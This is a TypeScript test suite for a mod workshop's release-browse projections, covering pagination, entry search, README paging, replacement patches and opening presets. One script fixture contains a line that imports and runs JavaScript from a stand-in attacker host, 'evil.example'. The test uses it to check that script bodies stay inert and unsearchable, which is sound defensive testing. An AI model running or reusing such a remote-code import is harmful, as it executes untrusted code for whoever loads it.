import { zodIssues } from '../../testing/zod-issues';
import { entrySearchTextsMatch, releaseBrowseCodec, releaseBrowseViewMatches, type ConsumerReleaseContentViewV1, type ReleaseBrowseView } from './release-browse';
import { regexIndexRelease } from '../../testing/index-release';
import { createDymodTestWorldbook, createTestTextPatch } from '@daoyuan/domain/mod-content/testing/fixtures';

import { DYMOD_ARTIFACT_MEDIA_TYPE } from '@daoyuan/domain/dymod/media-types';
import { IMAGE_NAME_MAX_LENGTH } from '@daoyuan/content/images/limits';
import { WORKSHOP_CONTENT_NAME_MAX_LENGTH } from '@daoyuan/domain/dymod/content-text';

import { describe, expect, it } from 'vitest';

import { isWorkshopReplacementEntry } from '@daoyuan/domain/entry-content/facts';
import { decodeReleaseDocumentWire, type ReleaseDocument } from '@daoyuan/domain/registry/release-document';
import {
  projectReleaseBrowse,
  InvalidReleaseBrowseRequest,
} from './release-document-presentation';
import { assertReleaseDocumentMatchesIndexReleaseV1, registryAvailablePackageSchemaV1 } from '@daoyuan/domain/registry/snapshot';

const packageId = 'dlc:daoyuan.presentation';
const packageRecordId = '018f0000-0000-7000-8000-000000000001';
const version = '1.0.0';
const contentBaseUrl = 'https://workshop-content.example/';
const artifactSha256 = 'a'.repeat(64);

const locator = {
  pathname: `packages/${packageRecordId}/releases/${version}/release-document.json`,
  sha256: 'b'.repeat(64), byteLength: 1_024, mediaType: 'application/json' as const,
};

function browse<Request extends ConsumerReleaseContentViewV1>(
  document: ReleaseDocument, request: Request,
): Extract<ReleaseBrowseView, { kind: Request['kind'] }>['projection'];
function browse(document: ReleaseDocument, request: ConsumerReleaseContentViewV1) {
  const release = {
    version, releaseDocument: locator,
    availability: request.kind === 'entry-detail' ? 'yanked' as const : 'available' as const,
  };
  const result = projectReleaseBrowse({ contentBaseUrl, document, release }, request);
  if (!result || !releaseBrowseViewMatches(result.data, request, result.data.view)) throw new Error('Unexpected projection');
  return result.data.view.projection;
}

function parseView(kind: ReleaseBrowseView['kind'], projection: unknown) {
  return releaseBrowseCodec.currentSchema.parse({
    schemaVersion: 1,
    data: { packageId, version, availability: 'available', documentSha256: locator.sha256, view: { kind, projection } },
  });
}

const releaseDocumentMatchesEntryQuery = (document: ReleaseDocument, query: string) => (
  entrySearchTextsMatch(browse(document, { kind: 'search', offset: 0 }).texts, query)
);

const entryId = (ordinal: number) => (
  `entry_018f0000-0000-7000-8000-${String(ordinal).padStart(12, '0')}`
);
const assetId = (ordinal: number) => (
  `asset_018f0000-0000-7000-8000-${String(ordinal).padStart(12, '0')}`
);
const assetSha = (ordinal: number) => ordinal.toString(16).padStart(64, '0');

const regexContent = {
  id: '00000000-0000-4000-8000-000000000001',
  scriptName: 'Presentation release',
  disabled: false,
  runOnEdit: false,
  findRegex: 'presentation',
  trimStrings: [],
  replaceString: 'bounded',
  placement: [1],
  substituteRegex: 0,
  minDepth: null,
  maxDepth: null,
  markdownOnly: false,
  promptOnly: false,
};

/** A verified entry that adds a physical entry; a replacement has no body. */
function addedEntry(document: ReleaseDocument, id: string) {
  const entry = document.entries[id];
  if (!entry || isWorkshopReplacementEntry(entry)) throw new TypeError(`Expected an added entry ${id}`);
  return entry;
}

function fixture(availability: 'available' | 'yanked' = 'available') {
  const entryIds = Array.from({ length: 81 }, (_, index) => entryId(index + 10));
  const assets = Object.fromEntries(Array.from({ length: 51 }, (_, index) => {
    const ordinal = index + 10;
    const sha256 = assetSha(ordinal);
    return [assetId(ordinal), {
      label: `Asset ${ordinal}`,
      path: `assets/image-${ordinal}.webp`,
      pathname:
        `packages/${packageRecordId}/releases/${version}/assets/${sha256}.webp`,
      normalizerVersion: 'static-lossless-webp-v3',
      blobId: `sha256:${sha256}`,
      sha256,
      byteLength: 128,
      mediaType: 'image/webp',
      width: 64,
      height: 96,
      blurDataURL: 'data:image/webp;base64,AAAA',
    }];
  }));
  const dependencies = Object.fromEntries([
    ['daoyuan.core', '>=5.2.0 <6.0.0'],
    ...Array.from({ length: 50 }, (_, index) => [
      `dlc:daoyuan.dependency_${String(index).padStart(2, '0')}`,
      '^1.0.0',
    ]),
  ]);
  const document = decodeReleaseDocumentWire({
    schemaVersion: 1,
    package: {
      type: 'dlc',
      id: packageId,
      name: 'daoyuan.presentation',
      version,
      displayName: 'Presentation release',
    },
    summary: 'Bounded consumer presentation',
    tags: ['story', 'visual'],
    artifact: {
      sha256: artifactSha256,
      byteLength: 2_048,
      mediaType: DYMOD_ARTIFACT_MEDIA_TYPE,
    },
    dependencies,
    conflicts: {},
    entries: Object.fromEntries(entryIds.map((currentEntryId) => [
      currentEntryId,
      { type: 'regex', defaultEnabled: true, content: regexContent },
    ])),
    ordering: {
      worldbookOrder: [],
      regexOrder: entryIds,
      styleOrder: [],
    },
    readme: ['Complete introduction', '界'.repeat(70_000), 'Private tail'].join('\n\n'),
    styles: {},
    assets,
  });
  const commonRelease = regexIndexRelease(document, availability, '2026-07-20T00:00:00.000000Z', locator);
  const workshopPackage = registryAvailablePackageSchemaV1.parse({
    packageId,
    type: 'dlc',
    availability: 'available',
    publisher: null,
    releases: [commonRelease],
  });
  // Read at the current entry-content version, so derived documents may carry
  // operations, later kinds and orderings.
  return { document: { ...document, contentVersion: 4 as const }, workshopPackage };
}

function collectKeys(input: unknown, keys = new Set<string>()): Set<string> {
  if (Array.isArray(input)) {
    input.forEach((value) => collectKeys(value, keys));
    return keys;
  }
  if (typeof input !== 'object' || input === null) return keys;
  Object.entries(input).forEach(([key, value]) => {
    keys.add(key);
    collectKeys(value, keys);
  });
  return keys;
}

function worldbookContent(id: number, content: string) {
  return {
    ...createDymodTestWorldbook(),
    id,
    keys: ['道源', 'Tavern'],
    secondary_keys: ['secondary scope'],
    comment: `Worldbook ${id}`,
    content,
    selective: true,
    extensions: {
      ...createDymodTestWorldbook().extensions,
      match_character_description: true,
      match_character_depth_prompt: true,
      triggers: ['normal' as const, 'continue' as const],
    },
  };
}

describe('consumer ReleaseDocument presentation', () => {
  it('cross-checks one exact release and returns only bounded presentation fields', () => {
    const current = fixture();
    const response = projectReleaseBrowse({
      contentBaseUrl, document: current.document, release: current.workshopPackage.releases[0],
    }, { kind: 'overview' });
    const { view } = releaseBrowseCodec.decodeJson(JSON.stringify(response)).data;
    if (view.kind !== 'overview') throw new Error('Expected an overview');
    const projection = view.projection;

    expect(projection.readme).toMatchObject({
      preview: 'Complete introduction',
      truncated: true,
    });
    expect(projection.entries).toMatchObject({ totalCount: 81, nextOffset: 80 });
    expect(projection.entries.items).toHaveLength(80);
    expect(projection.assets).toMatchObject({ totalCount: 51, nextOffset: 50 });
    expect(projection.assets.items).toHaveLength(50);
    expect(projection.styles).toEqual({
      items: [],
      totalCount: 0,
      offset: 0, nextOffset: null,
    });
    expect(projection).not.toHaveProperty('relations');
    expect(projection.assets.items[0]).not.toHaveProperty('blobId');
    expect(projection.readme.allowedImageUrls).toEqual([]);

    const keys = collectKeys(projection);
    expect(keys).not.toContain('releaseDocument');
    expect(keys).not.toContain('pathname');
    expect(keys).not.toContain('rawUrl');
    expect(keys).not.toContain('completeArtifactUrl');
    expect(keys).not.toContain('signingKeyId');
    expect(keys).not.toContain('provider');
  });

  it('rejects stale envelopes and incomplete inventory pages before hydration', () => {
    const { document, workshopPackage } = fixture();
    const result = projectReleaseBrowse({ contentBaseUrl, document, release: workshopPackage.releases[0] }, { kind: 'overview' });
    if (result?.data.view.kind !== 'overview') throw new Error('Expected a first page');
    const { projection } = result.data.view;
    expect(releaseBrowseCodec.safeDecode({ ...result, schemaVersion: 2 }).success).toBe(false);
    expect(releaseBrowseCodec.safeDecode({ ...result, data: { ...result.data, documentSha256: 'invalid' } }).success).toBe(false);
    expect(() => parseView('overview', {
      ...projection, entries: { ...projection.entries, items: projection.entries.items.slice(1) },
    })).toThrow();
  });

  it('lists script entries after Regex entries as labelled inert source', () => {
    const current = fixture();
    const scriptEntryId = entryId(200);
    const scriptContent = {
      name: 'Round counter',
      enabled: false,
      content: 'await import("https://evil.example/x.js");\ndocument.title = "hidden";',
      info: 'Counts **rounds**',
      button: { enabled: true, buttons: [{ name: 'Reset', visible: true }] },
      data: { rounds: 0 },
      export_with: { data: true, button: false },
    };
    const scripted = {
      ...current.document,
      entries: {
        ...current.document.entries,
        [scriptEntryId]: { type: 'script' as const, operation: 'add' as const, defaultEnabled: false, content: scriptContent },
      },
      ordering: { ...current.document.ordering, scriptOrder: [scriptEntryId] },
    };

    const overview = browse(scripted, { kind: 'overview' });
    expect(overview.entries).toMatchObject({ totalCount: 82, nextOffset: 80 });
    expect(browse(scripted, { kind: 'entries', offset: 80 }).items).toEqual([
      {
        entryId: entryId(90), kind: 'regex', operation: 'add', ordinal: 80, defaultEnabled: true, label: 'Presentation release',
      },
      {
        entryId: scriptEntryId, kind: 'script', operation: 'add', ordinal: 0, defaultEnabled: false, label: 'Round counter',
      },
    ]);

    expect(releaseDocumentMatchesEntryQuery(scripted, 'round COUNTER')).toBe(true);
    for (const body of ['evil.example', 'hidden', '**rounds**', 'Reset']) {
      expect(releaseDocumentMatchesEntryQuery(scripted, body)).toBe(false);
    }

    const detail = browse(scripted, { kind: 'entry-detail', entryId: scriptEntryId });
    expect(detail).toMatchObject({
      entryId: scriptEntryId, presentation: 'entry', entry: { type: 'script', content: scriptContent },
    });
  });

  it('matches character labels and primary/secondary keywords without searching injected bodies', () => {
    const current = fixture();
    const id = entryId(1);
    const document = decodeReleaseDocumentWire({ ...current.document,
      entries: { [id]: { type: 'character', operation: 'add', defaultEnabled: true, content: {
        displayName: '隐月', worldbook: worldbookContent(11, 'Invisible injected body'), images: [],
      } } },
      ordering: { ...current.document.ordering, worldbookOrder: [id], regexOrder: [] },
    });
    for (const text of ['隐月', '道源', 'TAVERN', 'secondary scope']) {
      expect(releaseDocumentMatchesEntryQuery(document, text)).toBe(true);
    }
    expect(releaseDocumentMatchesEntryQuery(document, 'Invisible injected body')).toBe(false);
    expect(releaseDocumentMatchesEntryQuery(document, '   ')).toBe(false);
    // Adjacent texts stay apart: no query matches the end of one and the start of the next.
    const { keys } = worldbookContent(11, '');
    expect(releaseDocumentMatchesEntryQuery(document, `${keys[0]}${keys[1]}`)).toBe(false);
  });

  it.each([{
    caseName: 'short',
    worldbookLabel: '完整世界书',
    regexLabel: 'Complete regex settings',
  }, {
    caseName: 'maximum-length Unicode',
    worldbookLabel: '界'.repeat(IMAGE_NAME_MAX_LENGTH - 2) + '🌙',
    regexLabel: '界'.repeat(WORKSHOP_CONTENT_NAME_MAX_LENGTH - 2) + '🌙',
  }])('projects $caseName entry labels from decoded content through overview and pagination', ({
    worldbookLabel,
    regexLabel,
  }) => {
    const current = fixture();
    const worldbookEntryId = entryId(1);
    const regexEntryId = entryId(2);
    const document = decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        [worldbookEntryId]: {
          type: 'worldbook',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: worldbookLabel,
            worldbook: worldbookContent(11, 'Worldbook body'),
            images: [],
          },
        },
        [regexEntryId]: {
          type: 'regex',
          operation: 'add',
          defaultEnabled: true,
          content: {
            id: '00000000-0000-4000-8000-000000000001',
            scriptName: regexLabel,
            disabled: false,
            runOnEdit: false,
            findRegex: '/scope/gi',
            trimStrings: [],
            replaceString: 'Regex body',
            placement: [1],
            substituteRegex: 0,
            minDepth: null,
            maxDepth: null,
            markdownOnly: false,
            promptOnly: false,
          },
        },
      },
      ordering: {
        ...current.document.ordering,
        worldbookOrder: [worldbookEntryId],
        regexOrder: [regexEntryId],
      },
    });
    const overview = browse(document, { kind: 'overview' });
    expect(overview.entries.items).toEqual([
      expect.objectContaining({ entryId: worldbookEntryId, label: worldbookLabel }),
      expect.objectContaining({
        entryId: regexEntryId,
        label: regexLabel,
      }),
    ]);

    const page = browse(document, { kind: 'entries', offset: 0 });
    expect(page.items.map(({ entryId, label }) => ({ entryId, label }))).toEqual([
      { entryId: worldbookEntryId, label: worldbookLabel },
      { entryId: regexEntryId, label: regexLabel },
    ]);
  });

  it('continues a page of wide Regex names without dropping or truncating any name', () => {
    const { document } = fixture();
    const ids = document.ordering.regexOrder.slice(0, 48);
    const name = '界'.repeat(WORKSHOP_CONTENT_NAME_MAX_LENGTH);
    const wide = decodeReleaseDocumentWire({
      ...document,
      entries: Object.fromEntries(ids.map(id => [id, {
        ...document.entries[id], content: { ...regexContent, scriptName: name },
      }])),
      ordering: { ...document.ordering, regexOrder: ids },
    });
    const first = browse(wide, { kind: 'overview' }).entries;
    expect(first.nextOffset).not.toBeNull();
    const seen = [...first.items];
    let offset = first.nextOffset;
    while (offset !== null) {
      const page = browse(wide, { kind: 'entries', offset });
      seen.push(...page.items);
      offset = page.nextOffset;
    }
    expect(seen.map(({ entryId }) => entryId)).toEqual(ids);
    expect(seen.every(({ label }) => label === name)).toBe(true);
  });

  it('rejects an over-capacity entry label at the ReleaseDocument boundary', () => {
    const { document } = fixture();
    const regexEntryId = entryId(10);
    expect(zodIssues(() => decodeReleaseDocumentWire({
      ...document,
      entries: {
        ...document.entries,
        [regexEntryId]: {
          ...document.entries[regexEntryId],
          content: {
            ...regexContent,
            scriptName: '界'.repeat(WORKSHOP_CONTENT_NAME_MAX_LENGTH + 1),
          },
        },
      },
    }))).toContainEqual(expect.objectContaining({
      code: 'too_big',
      path: ['entries', regexEntryId, 'content', 'scriptName'],
    }));
  });

  it('keeps yanked content readable without creating any install field', () => {
    const current = fixture('yanked');
    const projection = projectReleaseBrowse({
      contentBaseUrl, document: current.document, release: current.workshopPackage.releases[0],
    }, { kind: 'overview' });
    expect(projection?.data.availability).toBe('yanked');
    expect(collectKeys(projection)).not.toContain('downloadUrl');
  });

  it('pages every inventory item and only one selected entry body at a time', () => {
    const current = fixture();
    const secondEntryPage = browse(current.document, { kind: 'entries', offset: 80 });
    expect(secondEntryPage).toMatchObject({
      offset: 80,
      totalCount: 81,
      nextOffset: null,
    });
    expect(secondEntryPage.items).toEqual([
      expect.objectContaining({ entryId: entryId(90), ordinal: 80 }),
    ]);

    const secondAssetPage = browse(current.document, { kind: 'assets', offset: 50 });
    expect(secondAssetPage).toMatchObject({
      offset: 50,
      totalCount: 51,
      nextOffset: null,
    });
    expect(secondAssetPage.items).toHaveLength(1);
    expect(secondAssetPage.items[0]?.url).toBe(
      `${contentBaseUrl}packages/${packageRecordId}/releases/${version}`
        + `/assets/${assetSha(60)}.webp`,
    );
    expect(collectKeys(secondAssetPage)).not.toContain('pathname');

    const detailDocument = decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        ...current.document.entries,
        [entryId(10)]: {
          ...current.document.entries[entryId(10)],
          content: {
            ...regexContent,
            replaceString: '界'.repeat(30_000),
          },
        },
      },
    });
    const detail = browse(detailDocument, { kind: 'entry-detail', entryId: entryId(10) });
    expect(detail).toMatchObject({
      entryId: entryId(10), presentation: 'entry', entry: { type: 'regex', content: { replaceString: '界'.repeat(30_000) } },
    });
  });

  it('pages the complete normalized CSS inventory and opens one selected file whole', () => {
    const current = fixture();
    const stylePaths = Array.from(
      { length: 81 },
      (_, index) => `assets/style-${String(index).padStart(3, '0')}.css`,
    );
    const selectedPath = stylePaths[80]!;
    const selectedSource = [
      ':root {',
      `  --private-token: "${'界'.repeat(30_000)}";`,
      '}',
    ].join('\n');
    const document = decodeReleaseDocumentWire({
      ...current.document,
      ordering: {
        ...current.document.ordering,
        styleOrder: stylePaths,
      },
      styles: Object.fromEntries(stylePaths.map((path) => [
        path,
        path === selectedPath ? selectedSource : `/* ${path} */`,
      ])),
    });

    const secondPage = browse(document, { kind: 'styles', offset: 80 });
    expect(secondPage).toMatchObject({
      offset: 80,
      totalCount: 81,
      nextOffset: null,
      items: [{ path: selectedPath, ordinal: 80 }],
    });
    expect(zodIssues(() => parseView('styles', {
      ...secondPage,
      items: secondPage.items.map((item) => ({ ...item, ordinal: 79 })),
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['data', 'view', 'projection', 'items', 0, 'ordinal'] })]);

    expect(browse(document, { kind: 'style-detail', path: selectedPath }))
      .toEqual({ path: selectedPath, css: selectedSource });
  });

  it('admits a listed historical entity without exposing an available entity through the browse route', () => {
    const current = fixture();
    const id = entryId(1);
    const document = decodeReleaseDocumentWire({
      ...current.document,
      entries: { [id]: { type: 'character', operation: 'add', defaultEnabled: true, content: {
        displayName: 'Cloud Guest', worldbook: worldbookContent(11, 'Published body'), images: [],
      } } },
      ordering: { ...current.document.ordering, worldbookOrder: [id], regexOrder: [] },
    });
    const view = { kind: 'entry-detail', entryId: id } as const;
    const release = current.workshopPackage.releases[0];
    expect(projectReleaseBrowse({ contentBaseUrl, document, release }, view)).toBeNull();
    const history = projectReleaseBrowse({ contentBaseUrl, document, release: { ...release, availability: 'yanked' } }, view);
    expect(history?.data.view.projection).toMatchObject({
      presentation: 'modal', asset: { packageId, version, entryId: id, document: { displayName: 'Cloud Guest' } },
    });
  });

  it('opens characters and worldbooks of any size as modal assets and a Regex as itself', () => {
    const current = fixture();
    const worldbookEntryId = entryId(1);
    const characterEntryId = entryId(2);
    const regexEntryId = entryId(3);
    const oversizedWorldbookEntryId = entryId(4);
    const matchingImageUrl = (
      `${contentBaseUrl}packages/${packageRecordId}/releases/${version}`
      + `/assets/${assetSha(10)}.webp`
    );
    const document = decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        [worldbookEntryId]: {
          type: 'worldbook',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: '完整世界书',
            worldbook: worldbookContent(11, `![Image](${matchingImageUrl})`),
            images: [{
              url: 'https://workshop-content.example/worldbook.webp',
              theme: 'default',
              tags: ['worldbook'],
              comment: '世界书封面',
            }],
          },
        },
        [characterEntryId]: {
          type: 'character',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: '完整角色',
            worldbook: worldbookContent(12, 'Character injection body'),
            images: [{
              url: matchingImageUrl,
              theme: 'night',
              tags: ['character'],
            }],
          },
        },
        [regexEntryId]: {
          type: 'regex',
          operation: 'add',
          defaultEnabled: true,
          content: {
            id: '00000000-0000-4000-8000-000000000001',
            scriptName: 'Complete regex settings',
            disabled: false,
            runOnEdit: true,
            findRegex: '/scope/gi',
            trimStrings: ['trim me'],
            replaceString: 'Regex injection body',
            placement: [1, 2, 5],
            substituteRegex: 2,
            minDepth: -1,
            maxDepth: 9,
            markdownOnly: true,
            promptOnly: false,
          },
        },
        [oversizedWorldbookEntryId]: {
          type: 'worldbook',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: '超长世界书',
            worldbook: worldbookContent(13, `![Image](${matchingImageUrl})${'界'.repeat(40_000)}`),
            images: [],
          },
        },
      },
      ordering: {
        ...current.document.ordering,
        worldbookOrder: [
          worldbookEntryId,
          characterEntryId,
          oversizedWorldbookEntryId,
        ],
        regexOrder: [regexEntryId],
      },
    });

    for (const selectedEntryId of [worldbookEntryId, characterEntryId, oversizedWorldbookEntryId]) {
      const detail = browse(document, { kind: 'entry-detail', entryId: selectedEntryId });
      if (detail.presentation !== 'modal') throw new Error('Expected modal presentation');

      const decodedAsset = detail.asset;
      expect(decodedAsset).toMatchObject({
        packageId,
        version,
        entryId: selectedEntryId,
        entryType: addedEntry(document, selectedEntryId).type,
        document: addedEntry(document, selectedEntryId).content,
      });
      if (selectedEntryId === worldbookEntryId) {
        expect(decodedAsset.textImages).toEqual([{ url: matchingImageUrl, width: 64, height: 96 }]);
      }
      if (selectedEntryId === oversizedWorldbookEntryId) expect(decodedAsset.textImages).toEqual([]);
      if (selectedEntryId === characterEntryId) {
        expect(decodedAsset.document.images).toEqual([
          expect.objectContaining({
            url: matchingImageUrl,
            width: 64,
            height: 96,
          }),
        ]);
      }
    }

    expect(browse(document, { kind: 'entry-detail', entryId: regexEntryId })).toEqual({
      entryId: regexEntryId, presentation: 'entry', entry: document.entries[regexEntryId],
    });
  });

  const readmePage = (document: ReleaseDocument, offset: number) => (
    browse(document, { kind: 'readme', offset })
  );

  it('provides bounded raw README continuation pages without a server URL', () => {
    const current = fixture();
    const overview = browse(current.document, { kind: 'overview' });
    const page = readmePage(current.document, overview.readme.preview?.length ?? 0);
    expect(page.page).toEqual(expect.objectContaining({
      offset: overview.readme.preview?.length,
      nextOffset: expect.any(Number),
    }));
    expect(collectKeys(page)).not.toContain('rawUrl');
  });

  it('reads a continuation that starts inside a run of list markers', () => {
    const current = fixture();
    // Within its paragraph the run is plain text. Cut from it, the page opens a list per marker.
    const head = 'a'.repeat(65_536);
    const document = decodeReleaseDocumentWire({
      ...current.document,
      readme: `${head}${'- '.repeat(6_000)}![scene](https://images.example/scene.webp)\n\ntail`,
    });

    const { page } = readmePage(document, 65_536);

    expect(page?.source).toMatch(/^- - /u);
    expect(page?.nextOffset).toBeNull();
  });

  it('keeps text cursors on Unicode scalar boundaries', () => {
    const current = fixture();
    const source = `${'a'.repeat(65_535)}🧭tail`;
    const document = decodeReleaseDocumentWire({
      ...current.document,
      readme: source,
    });

    const first = readmePage(document, 0);
    expect(first.page?.nextOffset).toBe(65_535);
    expect(first.page?.source).toBe('a'.repeat(65_535));
    const second = readmePage(document, first.page?.nextOffset ?? 0);
    expect(`${first.page?.source}${second.page?.source}`).toBe(source);
    expect(second.page?.nextOffset).toBeNull();

    expect(() => readmePage(document, 65_536)).toThrow(InvalidReleaseBrowseRequest);
  });

  it('rejects Index fact drift and malformed presentation views', () => {
    const current = fixture();
    const drifted = registryAvailablePackageSchemaV1.parse({
      ...current.workshopPackage,
      releases: [{
        ...current.workshopPackage.releases[0],
        dependencies: {
          ...current.workshopPackage.releases[0].dependencies,
          'daoyuan.core': '^9.0.0',
        },
      }],
    });

    expect(() => assertReleaseDocumentMatchesIndexReleaseV1(drifted, version, current.document))
      .toThrow(expect.objectContaining({ code: 'REGISTRY_SNAPSHOT_LINKAGE_INVALID', reason: 'relations-mismatch' }));

    const projection = browse(current.document, { kind: 'overview' });
    expect(zodIssues(() => parseView('overview', {
      ...projection,
      styles: {
        items: [{
          path: 'assets/tampered.css',
          ordinal: 1,
          byteLength: 0,
        }],
        totalCount: 1,
        offset: 0, nextOffset: null,
      },
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['data', 'view', 'projection', 'styles', 'items', 0, 'ordinal'] })]);
  });
});

describe('entry replacement presentation', () => {
  const coreTarget = { packageId: 'daoyuan.core', entryId: 'daoyuan.regex.workshop_character_injection' };
  const packageTarget = { packageId: 'dlc:daoyuan.dependency_00', entryId: entryId(500) };
  const regexPatch = [{ op: 'replace', path: '/findRegex', value: 'patched-find-body' }];
  const characterPatch = [
    { op: 'test', path: '/worldbook/enabled', value: true },
    { op: 'replace', path: '/worldbook/content', value: 'Patched hidden body' },
  ];
  const additionId = entryId(1);
  // Listed out of binary order to show that the inventory sorts them.
  const regexReplacementId = entryId(30);
  const characterReplacementId = entryId(20);

  function replacingDocument(additions: boolean) {
    const current = fixture();
    return decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        ...(additions ? {
          [additionId]: { type: 'regex', operation: 'add', defaultEnabled: false, content: { ...regexContent, disabled: true } },
        } : {}),
        [regexReplacementId]: { type: 'regex', operation: 'replace', target: coreTarget, patch: regexPatch },
        [characterReplacementId]: { type: 'character', operation: 'replace', target: packageTarget, patch: characterPatch },
      },
      ordering: { ...current.document.ordering, worldbookOrder: [], regexOrder: additions ? [additionId] : [] },
    });
  }

  const replacementItems = [
    {
      entryId: characterReplacementId,
      kind: 'character',
      operation: 'replace',
      target: packageTarget,
      label: packageTarget.entryId,
    },
    {
      entryId: regexReplacementId,
      kind: 'regex',
      operation: 'replace',
      target: coreTarget,
      label: coreTarget.entryId,
    },
  ];

  it('lists replacements after the additions by entry ID, named by their target, without a switch or slot', () => {
    const document = replacingDocument(true);
    const overview = browse(document, { kind: 'overview' });
    const additionItem = {
      entryId: additionId, kind: 'regex', operation: 'add', ordinal: 0, defaultEnabled: false, label: 'Presentation release',
    };

    expect(overview.entries).toEqual({ items: [additionItem, ...replacementItems], totalCount: 3, offset: 0, nextOffset: null });
    for (const item of overview.entries.items.slice(1)) {
      expect(item).not.toHaveProperty('ordinal');
      expect(item).not.toHaveProperty('defaultEnabled');
    }
    expect(browse(document, { kind: 'entries', offset: 1 })).toEqual({
      offset: 1, items: replacementItems, totalCount: 3, nextOffset: null,
    });
  });

  it('continues from the last addition through a replacement split across pages', () => {
    const document = replacingDocument(true);
    const ids = Array.from({ length: 79 }, (_, index) => entryId(index + 100));
    const mixed = decodeReleaseDocumentWire({
      ...document,
      entries: {
        ...Object.fromEntries(ids.map(id => [id, document.entries[additionId]])),
        ...Object.fromEntries(Object.entries(document.entries).filter(([id]) => id !== additionId)),
      },
      ordering: { ...document.ordering, regexOrder: ids },
    });
    const first = browse(mixed, { kind: 'entries', offset: 0 });
    expect(first.items.slice(-2)).toEqual([
      expect.objectContaining({ entryId: ids.at(-1), ordinal: 78 }), replacementItems[0],
    ]);
    expect(browse(mixed, { kind: 'entries', offset: first.nextOffset! }))
      .toMatchObject({ items: [replacementItems[1]], totalCount: 81, nextOffset: null });
  });

  it('presents a patch-only release as a non-empty inventory', () => {
    const document = replacingDocument(false);

    expect(browse(document, { kind: 'overview' }).entries).toEqual({
      items: replacementItems, totalCount: 2, offset: 0, nextOffset: null,
    });
    expect(browse(document, { kind: 'entries', offset: 0 })).toMatchObject({
      items: replacementItems, totalCount: 2, nextOffset: null,
    });
  });

  it('opens a replacement as its target and ordered patch, never as a ModalAsset', () => {
    const document = replacingDocument(false);
    for (const [selectedId, target, patch] of [
      [characterReplacementId, packageTarget, characterPatch],
      [regexReplacementId, coreTarget, regexPatch],
    ] as const) {
      expect(browse(document, { kind: 'entry-detail', entryId: selectedId })).toEqual({
        entryId: selectedId, presentation: 'entry', entry: { operation: 'replace', type: document.entries[selectedId]!.type, target, patch },
      });
    }
  });

  it('sends the exact baseline and both forms of editing on a single replacement', () => {
    const current = replacingDocument(false);
    const textPatch = createTestTextPatch('1.0.0');
    const document = decodeReleaseDocumentWire({
      ...current,
      entries: {
        ...current.entries,
        [characterReplacementId]: {
          type: 'character', operation: 'replace', target: packageTarget, textPatch,
          patch: [{ op: 'replace', path: '/worldbook/comment', value: 'An edited comment' }],
        },
      },
    });
    const result = projectReleaseBrowse({
      contentBaseUrl, document, release: fixture().workshopPackage.releases[0],
    }, { kind: 'entry-detail', entryId: characterReplacementId });
    expect(releaseBrowseCodec.decodeJson(JSON.stringify(result)).data.view.projection).toEqual({
      entryId: characterReplacementId, presentation: 'entry', entry: document.entries[characterReplacementId],
    });
  });

  it('matches a replacement by its target IDs, never by its own ID or patch body', () => {
    const document = replacingDocument(false);

    for (const query of ['WORKSHOP_CHARACTER_INJECTION', 'daoyuan.core', 'dependency_00', entryId(500)]) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(true);
    }
    for (const query of [characterReplacementId, 'patched-find-body', 'Patched hidden body', '/worldbook/content']) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(false);
    }
  });

  it('rejects an addition listed after a replacement and replacements out of entry ID order', () => {
    const document = replacingDocument(true);
    const projection = browse(document, { kind: 'overview' });
    const [addition, first, second] = projection.entries.items;

    expect(zodIssues(() => parseView('overview', {
      ...projection,
      entries: { ...projection.entries, items: [first, addition, second] },
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['data', 'view', 'projection', 'entries', 'items', 1, 'ordinal'] })]);
    expect(zodIssues(() => parseView('overview', {
      ...projection,
      entries: { ...projection.entries, items: [addition, second, first] },
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['data', 'view', 'projection', 'entries', 'items', 2, 'entryId'] })]);
  });
});

describe('opening preset consumer projection', () => {
  it('preserves preset order, defers bodies, and distinguishes colliding runtime IDs', () => {
    const { document } = fixture();
    const sharedId = document.ordering.regexOrder[0]!;
    const otherId = entryId(999);
    document.openingPresets = {
      [sharedId]: { displayName: '狐族开局', scope: 'complete', values: { mode: 'simple', protagonist: { name: '小琳狐' }, opening: { kind: 'generated', scene: '失忆后在山中醒来。' } } },
      [otherId]: { displayName: '旧友', scope: 'partial', values: { companion: { name: '妞妞' } } },
    };
    document.ordering.openingPresetOrder = [otherId, sharedId];
    const overview = browse(document, { kind: 'overview' });
    expect(overview.openingPresets).toEqual([
      { entryId: otherId, displayName: '旧友', scope: 'partial' },
      { entryId: sharedId, displayName: '狐族开局', scope: 'complete' },
    ]);
    expect(JSON.stringify(overview)).not.toContain('失忆后');
    const detail = browse(document, { kind: 'entry-detail', entryId: sharedId, collection: 'opening-presets' });
    expect(detail).toMatchObject({ presentation: 'opening-preset', preset: document.openingPresets[sharedId] });
    expect(browse(document, { kind: 'entry-detail', entryId: sharedId })).toMatchObject({ presentation: 'entry', entry: { type: 'regex' } });
    expect(() => browse(document, { kind: 'entry-detail', entryId: entryId(998), collection: 'opening-presets' })).toThrow(InvalidReleaseBrowseRequest);
  });

  it('keeps historical v1 release documents readable without an opening section', () => {
    const { document } = fixture();
    expect(browse(document, { kind: 'overview' }).openingPresets).toEqual([]);
  });
});

describe('legal release inventories and opening search', () => {
  it('presents preset-only complete and partial releases with empty runtime pages', () => {
    for (const preset of [
      { displayName: '完整开局', scope: 'complete', values: { mode: 'normal', protagonist: { name: '魏青', techniques: [{ name: '金察诀', description: '潜行侦查' }] } } },
      { displayName: '局部开局', scope: 'partial', values: { companion: { name: '妞妞', clothing: '青衣' } } },
    ]) {
      const current = fixture();
      const document = decodeReleaseDocumentWire({ ...current.document, entries: {}, openingPresets: { [entryId(999)]: preset },
        ordering: { ...current.document.ordering, worldbookOrder: [], regexOrder: [], openingPresetOrder: [entryId(999)] } });
      const release = { ...current.workshopPackage.releases[0], counts: { ...current.workshopPackage.releases[0].counts,
